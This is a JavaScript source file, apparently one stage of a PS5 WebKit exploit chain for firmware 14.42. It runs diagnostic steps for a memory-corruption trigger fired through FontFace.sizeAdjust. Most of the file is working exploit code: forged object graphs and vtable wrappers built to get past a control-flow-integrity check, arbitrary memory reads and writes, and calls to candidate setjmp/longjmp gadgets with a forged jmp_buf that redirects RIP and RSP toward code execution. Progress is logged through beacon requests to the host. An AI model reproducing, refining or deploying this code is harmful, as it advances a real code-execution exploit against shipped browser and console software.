// Probe v13 diagnostics for the K1 trigger (PS5 14.42). Loaded after
// k1-locate-v7.js and before k1-test-v9.js. v13 adds step 4 (g1): test
// whether candidate D setjmp+0x1b behaves like the 14.40 G1 gadget.
// - k1_attr_probe(face): FontFace.sizeAdjust exposure and setter parse check.
// - k1_sync_mark(tag, data): synchronous XHR beacon to /beacon/<tag>. It
//   returns before the next native call, so the host log keeps the mark if
//   that call kills the WebProcess (sendBeacon can be dropped on a crash).
// - k1_do_fire(kind): one trigger call through k1_fire_attr. k1_exec calls
//   this one helper at one call site for every step, so the setjmp and
//   longjmp steps use the same JS/C stack chain (the saved stack must line
//   up when longjmp resumes the setjmp context; 14.20 elnino does the same).
// - k1_cf_counts(cf): P45 read of CF+0x60 (m_clients op count) and CF+0x64
//   (m_clients max count).
// - k1_diag_make(env): step helpers for the live CF+0x58 graph. Each step has
//   prepare(st) (stage writes, logs, sync mark before the trigger) and
//   finish(st, err) (result reads, logs, sync mark after the trigger); only
//   k1_exec calls k1_do_fire between them.
//   Stage areas inside K1_STAGE_GRAPH: W = g+0x400 (callable wrapper),
//   jmp_buf = g+0x800 (0xc8 bytes), fake arg object = g+0x900, g1_buf =
//   g+0xa00 (0xc8 bytes, step 4 forged jmp_buf).
//   The graph keeps W64(0xb0, W - 1): the WeakPtr that WeakHashSet::forEach
//   builds refs the WeakPtrImpl at graph+0xb0 once, so the observer
//   m_callback word at graph+0xb0 equals W during the callback. The graph
//   also keeps W64(0x20, graph+0x80): the fake client's
//   weakPtrFactory.m_impl points to the fake WeakPtrImpl at graph+0x80
//   (m_ptr = fake client at graph+0x18). Run 13 control (real table) gave
//   op 7 -> 6 with 3 live clients: iterateClients adds 2 ops per client
//   (loop ++ plus a contains() check; hypothesis supported, not proven).
//   v12 change: no stage vtable is used as a callable vtable. Run 13 (v11
//   step 1) died after K1-SYNC-1 when the observer chain reached
//   Function::call through the stage vtable at g+0x600. Runs 9/10 also died
//   with a stage copy of a client vtable. That fits a virtual-call CFI
//   check (no lib vtable type metadata), so every v12 step uses the elnino
//   14.20/14.22/14.23 wrapper: W+0 = candidate callable table
//   (VT - 0x3e878, real lib vtable with slot2 = the call-[W+0x10]([W+8])
//   thunk at VT - 0x29a9078), W+8 = argument, W+0x10 = function.
//   Steps (all trigger kind 'sa': sizeAdjust 111%/110%):
//   1 emptyObs: contains-pass + callback entry only. Graph as v11 but the
//     fake observer set (client+0x58 = graph+0x70) is emptied (table word
//     = 0), so CSSFontFaceSet::fontPropertyChanged runs m_cache.clear() and
//     forEach on an empty set and returns without a callable call.
//   1b callableRef: full graph, W+0 = candidate callable table, W+8 = fake
//     arg object (+0x10 = 0x21), W+0x10 = real client ref. Slot2 thunk
//     calls ref(argObj): argObj+0x10 moves 0x21 -> 0x22.
//   2 setjmpTest: W+8 = jmp_buf at g+0x800 (separate from W: the wrapper
//     vtable word at W+0 must not overlap jmp_buf+0 = saved RIP), W+0x10 =
//     candidate setjmp. ok via k1_sj_ok on the jmp_buf.
//   3 longjmpTest: wrapper rebuilt for candidate longjmp with the same
//     jmp_buf; longjmp resumes the step-2 context and the setter returns.
//   4 g1Test (v13): copy the step-2 jmp_buf to g+0xa00, forge RIP =
//     setjmp+0x1b and RSP = savedRsp-0x10, pre-write J1 at savedRsp-8,
//     then call candidate longjmp with J1. If setjmp+0x1b is G1, G1 pops
//     rdi = J1, saves a jmp_buf at J1 and returns to savedRip (RSP =
//     savedRsp+8), so the setter returns and J1+0 = savedRip, J1+0x10 =
//     savedRsp.
const K1_CALLABLE_OFF = 0x400;
const K1_JMPBUF_OFF = 0x800;
const K1_FAKE_ARG_OFF = 0x900;
const K1_FAKE_ARG_INIT = 0x21;
const K1_G1_JMPBUF_OFF = 0xa00;
const K1_CALLABLE_TABLE_DELTA = -0x3e878;
const K1_CALLABLE_SLOT0_DELTA = -0x31971c8;
const K1_CALLABLE_SLOT2_DELTA = -0x29a9078;

function k1_fire_attr(kind) {
  if (kind !== 'sa') throw new Error('K1_KIND');
  k1_adjust_toggle ^= 1;
  k1_target_face.sizeAdjust = K1_SIZE_ADJUST[k1_adjust_toggle];
}

function k1_err_text(e) {
  return String((e && e.name) || e) + ':' + String((e && e.message) || '').slice(0, 60);
}

function k1_do_fire(kind) {
  try {
    k1_fire_attr(kind);
    return 'ok';
  } catch (e) {
    return k1_err_text(e);
  }
}

function k1_sync_mark(tag, data) {
  try {
    const x = new XMLHttpRequest();
    x.open('POST', '/beacon/' + tag, false);
    x.setRequestHeader('Content-Type', 'text/plain');
    x.send(String(data));
  } catch (e) {}
}

function k1_cf_counts(cf) {
  fr_cache.clear();
  const b = fr_read_memory(cf + 0x60, 8, 'K1-CF-COUNTS-READ');
  return { op: rd_u32(b, 0), max: rd_u32(b, 4) };
}

function k1_attr_probe(face) {
  const hasSA = 'sizeAdjust' in face ? 1 : 0;
  let saThrow = 'none';
  try {
    face.sizeAdjust = 'zzz';
    saThrow = 'no-throw';
  } catch (e) {
    saThrow = String((e && e.name) || e).slice(0, 40);
  }
  let saBack = '';
  try {
    saBack = String(face.sizeAdjust);
  } catch (e) {
    saBack = 'ERR';
  }
  if (saThrow === 'no-throw') {
    try {
      delete face.sizeAdjust;
    } catch (e) {}
  }
  fr_log(
    'MEASURE-K1-ATTR',
    'hasSA=' + hasSA +
      '|throw=' + saThrow +
      '|back=' + saBack +
      '|hasDisplay=' + ('display' in face ? 1 : 0) +
      '|hasUR=' + ('unicodeRange' in face ? 1 : 0),
  );
  return hasSA;
}

function k1_diag_make(env) {
  const stageView = env.stageView;
  const stageRaw = env.stageRaw;
  const backing = env.backing;
  const vt = env.vt;
  const cf = env.cf;
  const g = K1_STAGE_GRAPH;
  const wOff = g + K1_CALLABLE_OFF;
  const jmpOff = g + K1_JMPBUF_OFF;
  const argOff = g + K1_FAKE_ARG_OFF;
  const callable = backing + wOff;
  const jmpBuf = backing + jmpOff;
  const argObj = backing + argOff;
  const g1Off = g + K1_G1_JMPBUF_OFF;
  const g1Buf = backing + g1Off;
  const wrapperImpl = backing + g + 0x80;
  // Empty function stub: vt - 0x31971c8 is client vtable slot 4 and slot 0
  // of the callable table candidate.
  const stub = vt + K1_CALLABLE_SLOT0_DELTA;
  const candTable = vt + K1_CALLABLE_TABLE_DELTA;
  const candSlot2 = vt + K1_CALLABLE_SLOT2_DELTA;
  if (!fr_is_module_like(stub)) throw new Error('K1_RET_STUB');
  fr_log('MEASURE-K1-VT-PRE', 'addr=' + hex64(fr_fake_client_vt) + '|cycles=' + fr_stage);
  const fvtRaw = fr_read_memory(fr_fake_client_vt, 0x40, 'K1-PROBE-VT-RAW');
  const fSlots = [];
  for (let i = 0; i < 8; i++) fSlots.push(rd_u64(fvtRaw, i * 8));
  const clientRef = fSlots[6];
  const clientDeref = fSlots[7];
  if (!fr_is_module_like(clientRef) || !fr_is_module_like(clientDeref)) throw new Error('K1_CLIENT_SLOTS');
  fr_log(
    'MEASURE-K1-VT',
    'stub=' + offhex(stub - vt) +
      '|s4=' + offhex(fSlots[4] - vt) +
      '|s6=' + offhex(clientRef - vt) +
      '|s7=' + offhex(clientDeref - vt) +
      '|W=' + hex64(callable) +
      '|BUF=' + hex64(jmpBuf) +
      '|ARG=' + hex64(argObj) +
      '|candTable=' + hex64(candTable) +
      '|cycles=' + fr_stage,
  );

  const wipeBytes = (off, len) => {
    for (let i = 0; i < len; i++) stageRaw[off + i] = 0;
  };
  const packReal = () => {
    k1_pack_graph(stageView, backing, cf + 0xa0, callable);
    k1_w64(stageView, g + 0x18, fr_fake_client_vt);
  };
  // elnino 14.20/14.22/14.23 wrapper: W+0 = callable table, W+8 = one
  // argument, W+0x10 = function; table slot2 calls [W+0x10]([W+8]).
  const wrapCand = (fn, argAddr) => {
    wipeBytes(wOff, K1_JMPBUF_SIZE);
    k1_w64(stageView, wOff, candTable);
    k1_w64(stageView, wOff + 8, argAddr);
    k1_w64(stageView, wOff + 0x10, fn);
  };
  const checkCandTable = () => {
    if (!fr_is_module_like(candTable)) throw new Error('K1_CALLABLE_RANGE');
    const tb = fr_read_memory(candTable, 24, 'K1-CALLABLE-TABLE');
    const s0 = rd_u64(tb, 0);
    const s1 = rd_u64(tb, 8);
    const s2 = rd_u64(tb, 16);
    const shapeOk = s0 === stub && s2 === candSlot2 && fr_is_module_like(s1) ? 1 : 0;
    fr_log(
      'MEASURE-K1-CALLABLE-TABLE',
      'table=' + hex64(candTable) +
        '|s0=' + offhex(s0 - vt) +
        '|s1=' + offhex(s1 - vt) +
        '|s2=' + offhex(s2 - vt) +
        '|expect2=' + offhex(candSlot2 - vt) +
        '|shapeOk=' + shapeOk +
        '|cycles=' + fr_stage,
    );
    if (!shapeOk) throw new Error('K1_CALLABLE_TABLE');
  };
  const post = (tag, name, d) => {
    fr_log(name, d);
    k1_sync_mark(tag, d);
  };

  const prepare = (st) => {
    if (st.op === 'emptyobs') {
      wipeBytes(wOff, K1_JMPBUF_SIZE);
      wipeBytes(argOff, 0x40);
      packReal();
      // Empty the fake observer set: m_fontModifiedObservers table word at
      // client+0x58 = graph+0x70. forEach over a null table runs no callback.
      k1_w64(stageView, g + 0x70, 0);
      k1_sync_mark('K1-SYNC-1', 'step=1|empty-obs|kind=' + st.kind + '|cycles=' + fr_stage);
    } else if (st.op === 'callable') {
      checkCandTable();
      wipeBytes(argOff, 0x40);
      stageView.setUint32(argOff + 0x10, K1_FAKE_ARG_INIT, true);
      wrapCand(clientRef, argObj);
      packReal();
      k1_sync_mark(
        'K1-SYNC-1B',
        'step=1b|callable|kind=' + st.kind + '|W=' + hex64(callable) + '|arg=' + hex64(argObj) + '|cycles=' + fr_stage,
      );
    } else if (st.op === 'setjmp') {
      wipeBytes(jmpOff, K1_JMPBUF_SIZE);
      wrapCand(st.fn, jmpBuf);
      packReal();
      k1_sync_mark(
        'K1-SYNC-2',
        'step=2|setjmp|kind=' + st.kind + '|sj=' + hex64(st.fn) + '|buf=' + hex64(jmpBuf) + '|cycles=' + fr_stage,
      );
    } else if (st.op === 'longjmp') {
      // Keep the jmp_buf at B from setjmp; rebuild only W.
      const sjRip = k1_read_stage_qword(stageView, jmpOff);
      const sjRsp = k1_read_stage_qword(stageView, jmpOff + 0x10);
      wrapCand(st.fn, jmpBuf);
      packReal();
      fr_log(
        'MEASURE-K1-LJ-PRE',
        'step=3|longjmp|kind=' + st.kind +
          '|lj=' + hex64(st.fn) +
          '|buf=' + hex64(jmpBuf) +
          '|rip=' + hex64(sjRip) +
          '|rsp=' + hex64(sjRsp) +
          '|cycles=' + fr_stage,
      );
      k1_sync_mark('K1-SYNC-3', 'step=3|longjmp|kind=' + st.kind + '|lj=' + hex64(st.fn) + '|cycles=' + fr_stage);
    } else if (st.op === 'g1') {
      // Step 4: candidate D setjmp+0x1b as G1. Copy the captured step-2
      // jmp_buf to g+0xa00, forge RIP = G1 and RSP = savedRsp - 0x10, then
      // call longjmp with it. FreeBSD setjmp.S longjmp pushes rdi (J1) at
      // savedRsp - 8 and later writes its RIP at [J1.rsp] and rets; G1 then
      // pops rdi = J1, reads its ret target [savedRsp] = savedRip, saves a
      // jmp_buf at J1 and returns to savedRip with RSP = savedRsp + 8 (the
      // step-2 return state). Pre-write J1 at savedRsp - 8 so the chain also
      // works if longjmp has no push rdi; the trigger call writes savedRip
      // at savedRsp.
      const sjRip = k1_read_stage_qword(stageView, jmpOff);
      const sjRsp = k1_read_stage_qword(stageView, jmpOff + 0x10);
      if (!sjRip || !sjRsp || !st.g1) throw new Error('K1_G1_NO_SJ');
      for (let i = 0; i < K1_JMPBUF_SIZE; i++) stageRaw[g1Off + i] = stageRaw[jmpOff + i];
      k1_w64(stageView, g1Off, st.g1);
      k1_w64(stageView, g1Off + 0x10, sjRsp - 0x10);
      wrapCand(st.fn, g1Buf);
      packReal();
      fr_sync_write_pointer(sjRsp - 8, g1Buf, 'K1-G1-STK');
      fr_log(
        'MEASURE-K1-G1-PRE',
        'step=4|g1|kind=' + st.kind +
          '|lj=' + hex64(st.fn) +
          '|g1=' + hex64(st.g1) +
          '|buf=' + hex64(g1Buf) +
          '|sjRip=' + hex64(sjRip) +
          '|sjRsp=' + hex64(sjRsp) +
          '|fakeRsp=' + hex64(sjRsp - 0x10) +
          '|cycles=' + fr_stage,
      );
      k1_sync_mark('K1-SYNC-4', 'step=4|g1|kind=' + st.kind + '|g1=' + hex64(st.g1) + '|buf=' + hex64(g1Buf) + '|cycles=' + fr_stage);
    } else {
      throw new Error('K1_STEP_OP');
    }
  };

  const finish = (st, err) => {
    const c28 = stageView.getUint32(g + 0x28, true);
    const cnt = k1_cf_counts(cf);
    if (st.op === 'emptyobs') {
      const arg10 = stageView.getUint32(wOff + 0x10, true);
      const g20 = k1_read_stage_qword(stageView, g + 0x20);
      const d =
        'step=1|empty-obs|kind=' + st.kind +
        '|arg10=0x' + hex32(arg10) +
        '|c28=0x' + hex32(c28) +
        '|g20ok=' + (g20 === wrapperImpl ? 1 : 0) +
        '|cfOp=' + cnt.op +
        '|cfMax=' + cnt.max +
        '|err=' + err +
        '|cycles=' + fr_stage;
      post('K1-POST-1', 'MEASURE-K1-EMPTY-OBS', d);
      return { ok: true };
    }
    if (st.op === 'callable') {
      const arg10 = stageView.getUint32(argOff + 0x10, true);
      const g78 = stageView.getUint32(g + 0x78, true);
      const g7c = stageView.getUint32(g + 0x7c, true);
      const gb0 = k1_read_stage_qword(stageView, g + 0xb0);
      const g20 = k1_read_stage_qword(stageView, g + 0x20);
      const d =
        'step=1b|callable|kind=' + st.kind +
        '|arg10=0x' + hex32(arg10) +
        '|c28=0x' + hex32(c28) +
        '|g78=' + g78 +
        '|g7c=' + g7c +
        '|gb0ok=' + (gb0 === callable - 1 ? 1 : 0) +
        '|g20ok=' + (g20 === wrapperImpl ? 1 : 0) +
        '|cfOp=' + cnt.op +
        '|cfMax=' + cnt.max +
        '|err=' + err +
        '|cycles=' + fr_stage;
      post('K1-POST-1B', 'MEASURE-K1-CALLABLE', d);
      return { ok: arg10 === K1_FAKE_ARG_INIT + 1 };
    }
    if (st.op === 'setjmp') {
      const q = [];
      for (let i = 0; i < 9; i++) q.push(k1_read_stage_qword(stageView, jmpOff + i * 8));
      const cw = stageView.getUint16(jmpOff + 0x40, true);
      const mx = stageView.getUint16(jmpOff + 0x44, true);
      const ok = k1_sj_ok(q[0], q[2], cw, mx) ? 1 : 0;
      const d =
        'step=2|setjmp|kind=' + st.kind +
        '|buf=' + hex64(jmpBuf) +
        '|rip=' + hex64(q[0]) +
        '|rbx=' + hex64(q[1]) +
        '|rsp=' + hex64(q[2]) +
        '|rbp=' + hex64(q[3]) +
        '|r12=' + hex64(q[4]) +
        '|r13=' + hex64(q[5]) +
        '|r14=' + hex64(q[6]) +
        '|r15=' + hex64(q[7]) +
        '|q8=' + hex64(q[8]) +
        '|cw=0x' + hex32(cw) +
        '|mx=0x' + hex32(mx) +
        '|c28=0x' + hex32(c28) +
        '|cfOp=' + cnt.op +
        '|cfMax=' + cnt.max +
        '|ok=' + ok +
        '|err=' + err +
        '|cycles=' + fr_stage;
      post('K1-POST-2', 'MEASURE-K1-SJ', d);
      return { ok: ok === 1, rip: q[0], rsp: q[2], cw: cw, mx: mx };
    }
    if (st.op === 'longjmp') {
      const d =
        'step=3|longjmp|kind=' + st.kind +
        '|returned=1' +
        '|c28=0x' + hex32(c28) +
        '|cfOp=' + cnt.op +
        '|cfMax=' + cnt.max +
        '|err=' + err +
        '|cycles=' + fr_stage;
      post('K1-POST-3', 'MEASURE-K1-LJ-POST', d);
      return { ok: true };
    }
    if (st.op === 'g1') {
      const q = [];
      for (let i = 0; i < 9; i++) q.push(k1_read_stage_qword(stageView, g1Off + i * 8));
      const cw = stageView.getUint16(g1Off + 0x40, true);
      const mx = stageView.getUint16(g1Off + 0x44, true);
      const sjRip = k1_read_stage_qword(stageView, jmpOff);
      const sjRsp = k1_read_stage_qword(stageView, jmpOff + 0x10);
      const ok = q[0] === sjRip && q[2] === sjRsp && cw === 0x037f ? 1 : 0;
      const d =
        'step=4|g1|kind=' + st.kind +
        '|returned=1' +
        '|buf=' + hex64(g1Buf) +
        '|q0=' + hex64(q[0]) +
        '|q1=' + hex64(q[1]) +
        '|q2=' + hex64(q[2]) +
        '|q3=' + hex64(q[3]) +
        '|q4=' + hex64(q[4]) +
        '|q5=' + hex64(q[5]) +
        '|q6=' + hex64(q[6]) +
        '|q7=' + hex64(q[7]) +
        '|q8=' + hex64(q[8]) +
        '|cw=0x' + hex32(cw) +
        '|mx=0x' + hex32(mx) +
        '|wantRip=' + hex64(sjRip) +
        '|wantRsp=' + hex64(sjRsp) +
        '|ok=' + ok +
        '|c28=0x' + hex32(c28) +
        '|cfOp=' + cnt.op +
        '|cfMax=' + cnt.max +
        '|err=' + err +
        '|cycles=' + fr_stage;
      post('K1-POST-4', 'MEASURE-K1-G1', d);
      return { ok: ok === 1 };
    }
    throw new Error('K1_STEP_OP');
  };

  return { prepare, finish, clientRef, callable, jmpBuf };
}
